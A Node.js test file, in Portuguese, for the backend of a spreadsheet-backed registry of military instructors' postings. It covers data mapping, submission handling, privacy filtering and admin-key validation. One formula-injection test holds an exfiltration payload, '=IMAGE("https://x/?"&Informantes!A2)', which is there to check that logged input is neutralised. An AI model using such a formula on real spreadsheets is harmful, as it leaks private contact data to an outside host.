const test = require('node:test'); const assert = require('node:assert/strict'); const b = require('./backend.js');

const CAB = b.CABECALHOS;
const AGORA = '2026-12-03T12:00:00.000Z';
// Monta valores de aba (como getDataRange().getValues()) a partir de objetos com campos em snake_case.
function aba(nome, linhas, ordem) {
  const cab = ordem || CAB[nome];
  return [cab.slice()].concat(linhas.map((l) => cab.map((c) => (l[c] === undefined ? '' : l[c]))));
}
function abasBase(extra = {}) {
  return Object.assign({
    Militares: aba('Militares', [
      { chave: 'm_lima', nome_guerra: 'LIMA', turma: '', token: 'tok-lima', criado_em: '2026-01-01', criado_por: 'm_rocha' },
      { chave: 'm_rocha', nome_guerra: 'ROCHA', turma: 1995, token: 'tok-rocha' }
    ]),
    Passagens: aba('Passagens', [
      { id: 'p1', chave: 'm_lima', ano: '2009', postos: 'Cap/Maj', funcoes: 'INSTRUTOR', status: 'PENDENTE',
        informado_por: 'm_rocha', corroborado_por: 'm_a; m_b' },
      { id: 'p2', chave: 'm_rocha', ano: 2010, postos: 'Cap', funcoes: 'INSTRUTOR', status: 'CONFIRMADO',
        confirmado_por: 'AUTODECLARADO', nota: 'segredo' }
    ]),
    Informantes: aba('Informantes', [
      { whatsapp: 5521998765432, chave: 'm_rocha', nome_guerra: 'ROCHA', turma: '1995', modo: 'PROPRIO',
        primeira_vez: '2026-01-01', ultima_vez: '2026-01-01' }
    ]),
    Log: aba('Log', [
      { em: '2026-01-01', id_envio: 'aceito-1', tipo: 'REGISTRAR', resultado: 'OK' },
      { em: '2026-01-01', id_envio: 'recusado-1', tipo: 'REGISTRAR', resultado: 'RECUSADO: Informe um WhatsApp válido' }
    ]),
    Alertas: aba('Alertas', []),
    Turmas: aba('Turmas', [{ ano: '1998', nome: 'Turma X' }, { ano: 1995, nome: 'Turma Y' }, { ano: '', nome: '' }])
  }, extra);
}

test('cabeçalhos exatos do modelo de dados', () => {
  assert.deepEqual(CAB.Militares, ['chave', 'nome_guerra', 'turma', 'nome_completo', 'token', 'criado_em', 'criado_por']);
  assert.deepEqual(CAB.Passagens, ['id', 'chave', 'ano', 'postos', 'funcoes', 'funcao_outra', 'status', 'informado_por',
    'corroborado_por', 'confirmado_por', 'nota', 'criado_em', 'atualizado_em']);
  assert.deepEqual(CAB.Informantes, ['whatsapp', 'chave', 'nome_guerra', 'turma', 'modo', 'primeira_vez', 'ultima_vez']);
  assert.deepEqual(CAB.Alertas, ['em', 'tipo', 'detalhe', 'resolvido']);
  assert.deepEqual(CAB.Log, ['em', 'id_envio', 'tipo', 'resultado', 'json']);
  assert.deepEqual(CAB.Turmas, ['ano', 'nome']);
});

test('linhasParaObjetos localiza colunas pelo cabeçalho, ignora linhas vazias e guarda o número da linha', () => {
  const v = [['nome_guerra', 'Chave ', 'extra'], ['SILVA', 'm_1', 'x'], ['', '', ''], ['COSTA', 'm_2', new Date('2026-01-02T03:04:05Z')]];
  const objs = b.linhasParaObjetos(v);
  assert.equal(objs.length, 2);
  assert.equal(objs[0].chave, 'm_1');
  assert.equal(objs[0].nomeGuerra, 'SILVA');
  assert.equal(objs[0]._linha, 2);
  assert.equal(objs[1]._linha, 4);
  assert.equal(objs[1].extra, '2026-01-02T03:04:05.000Z');
});

test('estadoDasAbas normaliza valores crus da planilha', () => {
  const e = b.estadoDasAbas(abasBase());
  const lima = e.militares.find((m) => m.chave === 'm_lima');
  assert.equal(lima.turma, null);
  assert.equal(e.militares.find((m) => m.chave === 'm_rocha').turma, 1995);
  const p1 = e.passagens.find((p) => p.id === 'p1');
  assert.equal(p1.ano, 2009);
  assert.deepEqual(p1.postos, ['Cap', 'Maj']);
  assert.deepEqual(p1.corroboradoPor, ['m_a', 'm_b']);
  assert.equal(e.informantes[0].whatsapp, '5521998765432');
  assert.equal(e.informantes[0].turma, 1995);
});

test('idsEnvio vêm só de envios aceitos no Log', () => {
  const e = b.estadoDasAbas(abasBase());
  assert.deepEqual(e.idsEnvio, ['aceito-1']);
});

test('ordem das colunas não importa', () => {
  const ordem = CAB.Passagens.slice().reverse();
  const abas = abasBase({ Passagens: aba('Passagens', [{ id: 'p9', chave: 'm_lima', ano: 2011, postos: 'Maj', funcoes: 'CMT', status: 'PENDENTE' }], ordem) });
  const p = b.estadoDasAbas(abas).passagens[0];
  assert.equal(p.id, 'p9');
  assert.equal(p.ano, 2011);
  assert.deepEqual(p.funcoes, ['CMT']);
});

test('objetoParaLinha une listas com / e ; e preserva colunas desconhecidas', () => {
  const cab = CAB.Passagens.concat(['obs_curador']);
  const atual = cab.map(() => 'velho');
  const linha = b.objetoParaLinha(cab, { id: 'p1', chave: 'm', ano: 2009, postos: ['Cap', 'Maj'], funcoes: ['INSTRUTOR', 'OUTRA'],
    funcaoOutra: 'Chefe', status: 'PENDENTE', informadoPor: 'm9', corroboradoPor: ['a', 'b'], confirmadoPor: '', nota: null,
    criadoEm: AGORA, atualizadoEm: AGORA }, atual);
  const col = (n) => linha[cab.indexOf(n)];
  assert.equal(col('postos'), 'Cap/Maj');
  assert.equal(col('funcoes'), 'INSTRUTOR/OUTRA');
  assert.equal(col('corroborado_por'), 'a;b');
  assert.equal(col('nota'), '');
  assert.equal(col('ano'), 2009);
  assert.equal(col('obs_curador'), 'velho');
});

test('interpretarPost: JSON inválido é recusado; válido é normalizado', () => {
  assert.equal(b.interpretarPost('{x').ok, false);
  assert.equal(b.interpretarPost('').ok, false);
  assert.equal(b.interpretarPost('[]').ok, false);
  const r = b.interpretarPost(JSON.stringify({ tipo: 'REGISTRAR', idEnvio: 'e1', informante: { turma: '1998' },
    itens: [{ turma: '', ano: '2009', postos: 'Cap/Maj', funcoes: 'INSTRUTOR' }] }));
  assert.equal(r.ok, true);
  assert.equal(r.sub.informante.turma, 1998);
  assert.equal(r.sub.itens[0].turma, null);
  assert.equal(r.sub.itens[0].ano, 2009);
  assert.deepEqual(r.sub.itens[0].postos, ['Cap', 'Maj']);
});

test('respostaPublica só devolve a whitelist', () => {
  const res = { ok: true, erros: [], avisos: ['a'], itens: [{ indice: 0, ok: true, erros: [], avisos: [] }], informanteChave: 'm1',
    avisar: [{ rotulo: 'Cap LIMA', token: 't1' }], militaresNovos: [{ token: 'x' }], passagensNovas: [{}], passagensAlteradas: [],
    informantesAtualizados: [{ whatsapp: '55' }], alertas: [{ tipo: 'X' }] };
  const r = b.respostaPublica(res);
  assert.deepEqual(Object.keys(r).sort(), ['avisar', 'avisos', 'erros', 'informanteChave', 'itens', 'ok']);
  assert.deepEqual(r.avisar, [{ rotulo: 'Cap LIMA', token: 't1' }]);
  assert.doesNotMatch(JSON.stringify(r), /whatsapp|militaresNovos|alertas/);
});

test('respostaDados: público, turmas ordenadas e anoAtual; sem dados privados', () => {
  const abas = abasBase();
  const d = b.respostaDados(b.estadoDasAbas(abas), abas.Turmas, 2026);
  assert.equal(d.ok, true);
  assert.equal(d.anoAtual, 2026);
  assert.deepEqual(d.turmas, [{ ano: 1995, nome: 'Turma Y' }, { ano: 1998, nome: 'Turma X' }]);
  assert.equal(d.publico.passagens.length, 2);
  assert.doesNotMatch(JSON.stringify(d), /tok-|segredo|5521|informadoPor/);
});

test('respostaConfirmacao: militar mínimo e passagens sem nota/informadoPor; token inválido', () => {
  const e = b.estadoDasAbas(abasBase());
  const c = b.respostaConfirmacao(e, 'tok-rocha');
  assert.equal(c.ok, true);
  assert.deepEqual(c.militar, { chave: 'm_rocha', nomeGuerra: 'ROCHA', turma: 1995 });
  assert.equal(c.passagens.length, 1);
  assert.equal(c.passagens[0].id, 'p2');
  assert.doesNotMatch(JSON.stringify(c), /segredo|tok-|informadoPor|nota/);
  assert.deepEqual(b.respostaConfirmacao(e, 'nao-existe'), { ok: false, erro: 'Link de confirmação inválido' });
  assert.deepEqual(b.respostaConfirmacao(e, ''), { ok: false, erro: 'Link de confirmação inválido' });
});

test('criarCtx gera chave m_ + 10 caracteres, ids e tokens únicos', () => {
  let n = 0;
  const uuid = () => { n++; return ('0000000' + n).slice(-8) + '-aaaa-bbbb-cccc-dddddddddddd'; };
  const ctx = b.criarCtx(AGORA, 2026, uuid);
  assert.equal(ctx.agora, AGORA);
  assert.equal(ctx.anoAtual, 2026);
  const k = ctx.gerarChave();
  assert.match(k, /^m_[0-9a-z]{10}$/);
  assert.notEqual(ctx.gerarChave(), k);
  assert.notEqual(ctx.gerarId(), ctx.gerarId());
  assert.ok(ctx.gerarToken().length >= 32);
});

function processar(abas, sub, agora = AGORA) {
  const estado = b.estadoDasAbas(abas);
  let n = 0;
  const ctx = b.criarCtx(agora, 2026, () => { n++; return 'abcdef' + ('0000' + n).slice(-4) + '-1111-2222-3333-444444444444'; });
  const res = b.processarSubmissao(estado, sub, ctx);
  return { estado, res, plano: b.planoDeGravacao(abas, res, sub, agora, JSON.stringify(sub)) };
}
const AUTO = { tipo: 'REGISTRAR', idEnvio: 'teste-1',
  informante: { modo: 'PROPRIO', nomeGuerra: 'Silva', turma: 1998, whatsapp: '21999990000', chave: null, identidadesNoAparelho: [] },
  itens: [{ nomeGuerra: 'Silva', turma: 1998, ano: 2010, postos: ['Cap'], funcoes: ['INSTRUTOR'] }] };

test('planoDeGravacao: autocadastro anexa militar, passagem, informante e log OK', () => {
  const { res, plano } = processar(abasBase(), AUTO);
  assert.equal(res.ok, true);
  const anexos = (aba) => plano.filter((o) => o.aba === aba && o.tipo === 'anexar');
  assert.equal(anexos('Militares').length, 1);
  const pas = anexos('Passagens')[0].objeto;
  assert.equal(pas.status, 'CONFIRMADO');
  assert.equal(pas.confirmadoPor, 'AUTODECLARADO');
  const infor = anexos('Informantes')[0].objeto;
  assert.equal(infor.whatsapp, '5521999990000');
  assert.equal(infor.primeiraVez, AGORA);
  assert.equal(infor.ultimaVez, AGORA);
  const log = anexos('Log')[0].objeto;
  assert.equal(log.idEnvio, 'teste-1');
  assert.equal(log.tipo, 'REGISTRAR');
  assert.equal(log.resultado, 'OK');
  assert.equal(plano[plano.length - 1].aba, 'Log');
});

test('planoDeGravacao: passagem alterada atualiza a linha certa; informante existente só muda ultima_vez', () => {
  const sub = { tipo: 'CONTESTAR', idEnvio: 'c1', passagemId: 'p1', motivo: 'ANO', texto: 'Foi 2010',
    informante: { modo: 'PROPRIO', nomeGuerra: 'ROCHA', turma: 1995, whatsapp: '21998765432', chave: 'm_rocha', identidadesNoAparelho: [] } };
  const { plano } = processar(abasBase(), sub);
  const upd = plano.find((o) => o.aba === 'Passagens');
  assert.equal(upd.tipo, 'atualizar');
  assert.equal(upd.linha, 2);
  assert.equal(upd.objeto.status, 'DIVERGENTE');
  const infor = plano.filter((o) => o.aba === 'Informantes');
  assert.equal(infor.length, 1);
  assert.equal(infor[0].tipo, 'atualizar');
  assert.equal(infor[0].linha, 2);
  assert.equal(infor[0].objeto.primeiraVez, '2026-01-01');
  assert.equal(infor[0].objeto.ultimaVez, AGORA);
});

test('planoDeGravacao: alertas vão para Alertas; envio recusado só gera Log RECUSADO', () => {
  const sub = Object.assign({}, AUTO, { idEnvio: 'x1', informante: Object.assign({}, AUTO.informante, { identidadesNoAparelho: ['m_outro'] }) });
  const { plano } = processar(abasBase(), sub);
  const al = plano.filter((o) => o.aba === 'Alertas');
  assert.equal(al.length, 1);
  assert.equal(al[0].objeto.tipo, 'APARELHO_MULTIPLAS_IDENTIDADES');
  assert.equal(al[0].objeto.resolvido, '');
  assert.equal(al[0].objeto.em, AGORA);

  const ruim = Object.assign({}, AUTO, { idEnvio: 'r1', informante: Object.assign({}, AUTO.informante, { whatsapp: '123' }) });
  const r = processar(abasBase(), ruim);
  assert.equal(r.res.ok, false);
  assert.equal(r.plano.length, 1);
  assert.equal(r.plano[0].aba, 'Log');
  assert.match(r.plano[0].objeto.resultado, /^RECUSADO: Informe um WhatsApp válido/);
});

test('retry com idEnvio recusado antes é processado; aceito antes é ignorado', () => {
  const reenvio = Object.assign({}, AUTO, { idEnvio: 'recusado-1' });
  assert.equal(processar(abasBase(), reenvio).res.passagensNovas.length, 1);
  const repetido = Object.assign({}, AUTO, { idEnvio: 'aceito-1' });
  const r = processar(abasBase(), repetido);
  assert.equal(r.res.ok, true);
  assert.equal(r.res.passagensNovas.length, 0);
  assert.deepEqual(r.plano.map((o) => o.aba), ['Log']);
});

test('alerta quando a chave de um militar é usada em modo PROPRIO por outro WhatsApp', () => {
  const sub = { tipo: 'REGISTRAR', idEnvio: 'i1',
    informante: { modo: 'PROPRIO', nomeGuerra: 'ROCHA', turma: 1995, whatsapp: '21911112222', chave: 'm_rocha', identidadesNoAparelho: [] },
    itens: [{ chave: 'm_rocha', nomeGuerra: 'ROCHA', turma: 1995, ano: 2011, postos: ['Cap'], funcoes: ['INSTRUTOR'] }] };
  const { res } = processar(abasBase(), sub);
  assert.ok(res.alertas.some((a) => a.tipo === 'CHAVE_COM_OUTRO_WHATSAPP'));
  const mesmo = Object.assign({}, sub, { informante: Object.assign({}, sub.informante, { whatsapp: '21998765432' }) });
  assert.ok(!processar(abasBase(), mesmo).res.alertas.some((a) => a.tipo === 'CHAVE_COM_OUTRO_WHATSAPP'));
});

test('json do Log é truncado no limite de célula', () => {
  const { plano } = processar(abasBase(), AUTO);
  assert.ok(plano.every((o) => o.aba !== 'Log' || o.objeto.json.length <= b.LIMITE_CELULA));
  const grande = b.linhaDeLog({ idEnvio: 'g', tipo: 'REGISTRAR' }, { ok: true, erros: [] }, AGORA, 'x'.repeat(60000));
  assert.equal(grande.json.length, b.LIMITE_CELULA);
});

test('curadoria: aprovar, rejeitar e resolver alerta', () => {
  assert.deepEqual(b.alteracaoCuradoria('APROVAR', 'cur@x.com', AGORA),
    { status: 'CONFIRMADO', confirmadoPor: 'CURADOR:cur@x.com', atualizadoEm: AGORA });
  assert.deepEqual(b.alteracaoCuradoria('REJEITAR', 'cur@x.com', AGORA), { status: 'REJEITADO', atualizadoEm: AGORA });
  assert.deepEqual(b.alteracaoCuradoria('RESOLVER', 'cur@x.com', AGORA), { resolvido: 'sim — cur@x.com em ' + AGORA });
  assert.throws(() => b.alteracaoCuradoria('X', 'a', AGORA));
});

test('planoMescla atualiza as passagens movidas, linha por linha', () => {
  const abas = abasBase({ Passagens: aba('Passagens', [
    { id: 'p1', chave: 'm_lima', ano: 2009, postos: 'Cap', funcoes: 'INSTRUTOR', status: 'PENDENTE', informado_por: 'm_x' },
    { id: 'p2', chave: 'm_rocha', ano: 2009, postos: 'Cap', funcoes: 'INSTRUTOR', status: 'CONFIRMADO', confirmado_por: 'AUTODECLARADO' }
  ]) });
  const plano = b.planoMescla(abas, 'm_rocha', 'm_lima', b.criarCtx(AGORA, 2026, () => 'u'));
  const p1 = plano.find((o) => o.objeto.id === 'p1');
  assert.equal(p1.tipo, 'atualizar');
  assert.equal(p1.linha, 2);
  assert.equal(p1.objeto.chave, 'm_rocha');
  assert.equal(p1.objeto.status, 'REJEITADO');
  assert.throws(() => b.planoMescla(abas, 'm_rocha', 'm_rocha', b.criarCtx(AGORA, 2026, () => 'u')), /diferentes/);
  assert.throws(() => b.planoMescla(abas, 'm_rocha', 'm_nao', b.criarCtx(AGORA, 2026, () => 'u')), /não encontrado/);
});

test('backupsParaApagar mantém as 30 cópias mais recentes', () => {
  const arqs = Array.from({ length: 33 }, (_, i) => ({ id: 'f' + i, criado: new Date(2026, 0, i + 1) }));
  const apagar = b.backupsParaApagar(arqs.slice().reverse(), 30);
  assert.deepEqual(apagar.sort(), ['f0', 'f1', 'f2']);
  assert.deepEqual(b.backupsParaApagar(arqs.slice(0, 5), 30), []);
});

// ---------- Fix round 1 ----------

test('objetoParaLinha neutraliza fórmulas (=, +, -, @, tab, CR) e strings que começam com apóstrofo', () => {
  const cab = ['nome_guerra', 'funcao_outra', 'nota', 'detalhe', 'tipo', 'json', 'ano'];
  const l = b.objetoParaLinha(cab, { nomeGuerra: '=1+1', funcaoOutra: '+cmd', nota: '-x', detalhe: '@SUM(A1)',
    tipo: '\tX', json: '\r=y', ano: -5 }, null);
  assert.deepEqual(l, ["'=1+1", "'+cmd", "'-x", "'@SUM(A1)", "'\tX", "'\r=y", -5]);
  assert.deepEqual(b.objetoParaLinha(['nota'], { nota: "'abc" }, null), ["''abc"]);
  assert.deepEqual(b.objetoParaLinha(['nota'], { nota: 'SILVA' }, null), ['SILVA']);
  assert.deepEqual(b.objetoParaLinha(['postos'], { postos: ['=Cap', 'Maj'] }, null), ["'=Cap/Maj"]);
});

test('neutralização: ida e volta pela planilha sem perda', () => {
  const valores = ['=1+1', '+cmd', '-x', '@SUM', "'abc", 'normal', '-'];
  const cab = ['nome_guerra'];
  const linhas = [cab].concat(valores.map((v) => b.objetoParaLinha(cab, { nomeGuerra: v }, null)));
  assert.deepEqual(b.linhasParaObjetos(linhas).map((o) => o.nomeGuerra), valores);
  // Se o Sheets consumir o apóstrofo de texto forçado, a leitura continua correta.
  assert.deepEqual(b.linhasParaObjetos([cab, ['=1+1'], ["'abc"]]).map((o) => o.nomeGuerra), ['=1+1', "'abc"]);
});

test('Log de corpo inválido com fórmula é neutralizado e truncado em 2000', () => {
  const corpo = '=IMAGE("https://x/?"&Informantes!A2)' + 'x'.repeat(5000);
  const p = b.interpretarPost(corpo);
  assert.equal(p.ok, false);
  const log = b.linhaDeLog({}, { ok: false, erros: p.erros }, AGORA, corpo);
  assert.equal(log.json.length, 2000);
  const linha = b.objetoParaLinha(CAB.Log, log, null);
  assert.equal(linha[CAB.Log.indexOf('json')].charAt(0), "'");
});

test('interpretarPost recusa corpo > 100 KB, mais de 50 itens e textos longos', () => {
  assert.match(b.interpretarPost('{"a":"' + 'x'.repeat(100001) + '"}').erros[0], /grande/);
  const base = { tipo: 'REGISTRAR', idEnvio: 'e1', informante: { nomeGuerra: 'SILVA', whatsapp: '21999990000' } };
  const itens = (n) => Array.from({ length: n }, () => ({ nomeGuerra: 'A', ano: 2009, postos: ['Cap'], funcoes: ['INSTRUTOR'] }));
  assert.equal(b.interpretarPost(JSON.stringify(Object.assign({}, base, { itens: itens(50) }))).ok, true);
  assert.match(b.interpretarPost(JSON.stringify(Object.assign({}, base, { itens: itens(51) }))).erros[0], /50 itens/);
  const longo = JSON.parse(JSON.stringify(base));
  longo.informante.nomeGuerra = 'x'.repeat(201);
  const r = b.interpretarPost(JSON.stringify(longo));
  assert.equal(r.ok, false);
  assert.match(r.erros[0], /nome de guerra.*200/);
  assert.deepEqual(r.resumo, { idEnvio: 'e1', tipo: 'REGISTRAR' });
  const texto = { tipo: 'CONTESTAR', idEnvio: 'c', informante: base.informante, passagemId: 'p1', motivo: 'OUTRO', texto: 'y'.repeat(500) };
  assert.equal(b.interpretarPost(JSON.stringify(texto)).ok, true);
  texto.texto += 'y';
  assert.match(b.interpretarPost(JSON.stringify(texto)).erros[0], /texto.*500/);
  const nc = Object.assign({}, base, { itens: [{ nomeGuerra: 'A', nomeCompleto: 'z'.repeat(500), ano: 2009, postos: [], funcoes: [] }] });
  assert.equal(b.interpretarPost(JSON.stringify(nc)).ok, true);
  const listaLonga = Object.assign({}, base, { tipo: 'CORROBORAR', passagemIds: Array.from({ length: 201 }, (_, i) => 'p' + i) });
  assert.equal(b.interpretarPost(JSON.stringify(listaLonga)).ok, false);
});

test('backupsParaApagar só considera arquivos com o prefixo de backup', () => {
  const pre = 'Backup Memória C Inf — ';
  const arqs = Array.from({ length: 32 }, (_, i) => ({ id: 'f' + i, nome: pre + i, criado: new Date(2026, 0, i + 1) }))
    .concat([{ id: 'alheio', nome: 'Planilha pessoal', criado: new Date(2020, 0, 1) }]);
  assert.deepEqual(b.backupsParaApagar(arqs, 30, pre).sort(), ['f0', 'f1']);
});

test('planoMescla remapeia informado_por, corroborado_por e Informantes.chave', () => {
  const abas = abasBase({
    Passagens: aba('Passagens', [
      { id: 'p1', chave: 'm_x', ano: 2009, postos: 'Cap', funcoes: 'INSTRUTOR', status: 'PENDENTE', informado_por: 'm_lima', corroborado_por: 'm_a;m_lima' },
      { id: 'p2', chave: 'm_rocha', ano: 2010, postos: 'Cap', funcoes: 'INSTRUTOR', status: 'PENDENTE', informado_por: 'm_x', corroborado_por: 'm_lima' },
      { id: 'p3', chave: 'm_y', ano: 2011, postos: 'Cap', funcoes: 'INSTRUTOR', status: 'PENDENTE', informado_por: 'm_z', corroborado_por: 'm_rocha;m_lima' },
      { id: 'p4', chave: 'm_y', ano: 2012, postos: 'Cap', funcoes: 'INSTRUTOR', status: 'PENDENTE', informado_por: 'm_z', corroborado_por: 'm_a' }
    ]),
    Informantes: aba('Informantes', [
      { whatsapp: '5521911112222', chave: 'm_lima', nome_guerra: 'LIMA', modo: 'PROPRIO' },
      { whatsapp: '5521933334444', chave: 'm_y', nome_guerra: 'Y', modo: 'PROPRIO' }
    ])
  });
  const plano = b.planoMescla(abas, 'm_rocha', 'm_lima', b.criarCtx(AGORA, 2026, () => 'u'));
  const pas = (id) => plano.find((o) => o.aba === 'Passagens' && o.objeto.id === id);
  assert.equal(pas('p1').objeto.informadoPor, 'm_rocha');
  assert.deepEqual(pas('p1').objeto.corroboradoPor, ['m_a']); // quem informou não corrobora o mesmo registro
  assert.deepEqual(pas('p2').objeto.corroboradoPor, []); // autocorroboração do militar mantido cai
  assert.deepEqual(pas('p3').objeto.corroboradoPor, ['m_rocha']); // sem duplicata
  assert.equal(pas('p4'), undefined);
  const inf = plano.filter((o) => o.aba === 'Informantes');
  assert.equal(inf.length, 1);
  assert.equal(inf[0].linha, 2);
  assert.equal(inf[0].objeto.chave, 'm_rocha');
});

// ---------- Dois links ----------

test('chaveGestorValida: só a chave exata guardada; sem chave guardada ninguém entra', () => {
  const G = 'a1b2c3d4e5f60718293a4b5c6d7e8f90';
  assert.equal(b.chaveGestorValida(G, G), true);
  assert.equal(b.chaveGestorValida('errada', G), false);
  assert.equal(b.chaveGestorValida('', G), false);
  assert.equal(b.chaveGestorValida(undefined, G), false);
  assert.equal(b.chaveGestorValida(null, G), false);
  assert.equal(b.chaveGestorValida(' ' + G, G), false);
  assert.equal(b.chaveGestorValida(G + ' ', G), false);
  assert.equal(b.chaveGestorValida(G.toUpperCase(), G), false);
  assert.equal(b.chaveGestorValida([G], G), false);
  assert.equal(b.chaveGestorValida({ toString: () => G }, G), false);
  assert.equal(b.chaveGestorValida(123, '123'), false);
  // propriedade não definida, vazia ou só espaços: nega a todos, inclusive a quem manda o mesmo valor
  [null, undefined, '', '   ', 42].forEach((guardada) => {
    assert.equal(b.chaveGestorValida(guardada, guardada), false);
    assert.equal(b.chaveGestorValida('', guardada), false);
    assert.equal(b.chaveGestorValida(undefined, guardada), false);
  });
  assert.deepEqual(b.respostaAcessoRestrito(), { ok: false, erro: 'Acesso restrito' });
});

test('novaChaveGestor e linkGestor', () => {
  let n = 0;
  const uuid = () => ['1b4e28ba-2fa1-11d2-883f-0016d3cca427', '6fa459ea-ee8a-3ca4-894e-db77e160355e'][n++ % 2];
  const k = b.novaChaveGestor(uuid);
  assert.match(k, /^[0-9a-f]{32,}$/);
  assert.ok(k.length >= 24);
  assert.notEqual(b.novaChaveGestor(uuid), b.novaChaveGestor(uuid));
  assert.throws(() => b.novaChaveGestor(() => 'curta'));
  assert.equal(b.linkGestor('abc'), 'https://cinf-instrucoes.github.io/memoria-instrutores-cinf/#gestor/abc');
});

test('respostaBasico: só turmas e anoAtual, nada do registro', () => {
  const abas = abasBase();
  const d = b.respostaBasico(abas.Turmas, 2026);
  assert.deepEqual(d, { ok: true, turmas: [{ ano: 1995, nome: 'Turma Y' }, { ano: 1998, nome: 'Turma X' }], anoAtual: 2026 });
  assert.doesNotMatch(JSON.stringify(d), /militares|passagens|publico|whatsapp|token|LIMA|ROCHA|5521/i);
});

test('processarSubmissao: reenvio devolve a chave só a quem mandou o envio original', () => {
  const AUTO = { tipo: 'REGISTRAR', idEnvio: 'auto-1',
    informante: { modo: 'PROPRIO', nomeGuerra: 'ROCHA', turma: 1995, whatsapp: '(21) 99876-5432', chave: null, identidadesNoAparelho: [] },
    itens: [{ nomeGuerra: 'ROCHA', turma: 1995, ano: 2011, postos: ['Cap'], funcoes: ['INSTRUTOR'] }] };
  const abas = abasBase({ Log: aba('Log', [{ em: '2026-01-01', id_envio: 'auto-1', tipo: 'REGISTRAR', resultado: 'OK', json: JSON.stringify(AUTO) }]) });
  const ctx = b.criarCtx(AGORA, 2026, () => 'u');
  const res = b.processarSubmissao(b.estadoDasAbas(abas), AUTO, ctx, abas.Log);
  assert.equal(res.informanteChave, 'm_rocha');
  assert.equal(res.militaresNovos.length + res.passagensNovas.length + res.informantesAtualizados.length, 0);
  // Mesmo idEnvio com o WhatsApp de outra pessoa: nada.
  const outro = JSON.parse(JSON.stringify(AUTO));
  outro.informante.whatsapp = '21911112222';
  const abas2 = abasBase({
    Log: aba('Log', [{ em: '2026-01-01', id_envio: 'auto-1', tipo: 'REGISTRAR', resultado: 'OK', json: JSON.stringify(outro) }]) });
  assert.equal(b.processarSubmissao(b.estadoDasAbas(abas2), AUTO, ctx, abas2.Log).informanteChave, null);
  // Log ilegível ou sem a linha: nada.
  const abas3 = abasBase({ Log: aba('Log', [{ em: '2026-01-01', id_envio: 'auto-1', tipo: 'REGISTRAR', resultado: 'OK', json: '{trunc' }]) });
  assert.equal(b.processarSubmissao(b.estadoDasAbas(abas3), AUTO, ctx, abas3.Log).informanteChave, null);
  assert.equal(b.processarSubmissao(b.estadoDasAbas(abas3), AUTO, ctx).informanteChave, null);
});

test('resposta do POST a um estranho não revela nada de outros militares', () => {
  const abas = abasBase({
    Militares: aba('Militares', [
      { chave: 'm_lima', nome_guerra: 'LIMA', turma: '', token: 'tok-lima' },
      { chave: 'm_costa', nome_guerra: 'COSTA', turma: 2001, token: 'tok-costa' },
      { chave: 'm_rocha', nome_guerra: 'ROCHA', turma: 1995, token: 'tok-rocha' }
    ]),
    Passagens: aba('Passagens', [
      { id: 'p1', chave: 'm_lima', ano: 2003, postos: 'Maj', funcoes: 'QEMA2', status: 'CONFIRMADO', confirmado_por: 'AUTODECLARADO', informado_por: 'm_lima' },
      { id: 'p2', chave: 'm_costa', ano: 2011, postos: 'Cap', funcoes: 'INSTRUTOR', status: 'PENDENTE', informado_por: 'm_rocha' },
      { id: 'p3', chave: 'm_rocha', ano: 2007, postos: 'Cap', funcoes: 'INSTRUTOR', status: 'CONFIRMADO', confirmado_por: 'AUTODECLARADO', nota: 'segredo' }
    ]),
    Informantes: aba('Informantes', [
      { whatsapp: '5521998765432', chave: 'm_rocha', nome_guerra: 'ROCHA', turma: 1995, modo: 'PROPRIO' },
      { whatsapp: '5521977776666', chave: 'm_lima', nome_guerra: 'LIMA', turma: '', modo: 'PROPRIO' }
    ])
  });
  const estranho = { modo: 'PARA_OUTRO', nomeGuerra: 'NOVATO', turma: 2010, whatsapp: '21955554444', chave: null, identidadesNoAparelho: ['m_rocha'] };
  const sub = { tipo: 'REGISTRAR', idEnvio: 'x-1', informante: estranho, itens: [
    { nomeGuerra: 'Lima', turma: null, ano: 2004, postos: ['Cap'], funcoes: ['INSTRUTOR'] },       // contradiz Maj em 2003
    { nomeGuerra: 'Costa', turma: 2001, ano: 2011, postos: ['Cap'], funcoes: ['INSTRUTOR'] },      // igual ao pendente de terceiro
    { nomeGuerra: 'Rocha', turma: 1995, ano: 2007, postos: ['Cap'], funcoes: ['CMT'] },            // diverge do confirmado
    { nomeGuerra: 'Brito', turma: 2005, ano: 2012, postos: ['Cap'], funcoes: ['INSTRUTOR'] }       // novo
  ] };
  let n = 0;
  const res = b.processarSubmissao(b.estadoDasAbas(abas), sub, b.criarCtx(AGORA, 2026, () => 'abcdef' + (n++) + '0123456789abcdef0123456'), abas.Log);
  const r = b.respostaPublica(res);
  assert.equal(r.ok, true);
  const json = JSON.stringify(r);
  // Nada sobre os outros: nomes, chaves, tokens, WhatsApps, anos e postos que o estranho não mandou, contagens.
  assert.doesNotMatch(json, /LIMA|COSTA|ROCHA|m_lima|m_costa|m_rocha|tok-|5521|2003|Maj|QEMA|segredo|corrobor|instrutor em/i);
  assert.equal(r.informanteChave, null);
  assert.deepEqual(r.erros, []);
  assert.deepEqual(r.avisos, []);
  r.itens.forEach((i) => { assert.equal(i.ok, true); assert.deepEqual(i.erros, []); });
  // Só o colega criado por este envio volta em avisar (por desenho, com o token dele).
  assert.equal(r.avisar.length, 1);
  assert.match(r.avisar[0].rotulo, /BRITO/);
  const novo = res.militaresNovos.find((m) => m.nomeGuerra === 'BRITO');
  assert.equal(r.avisar[0].token, novo.token);
  // As incoerências vão só para a aba Alertas.
  assert.ok(res.alertas.some((a) => a.tipo === 'PROGRESSAO_INCOERENTE'));
});
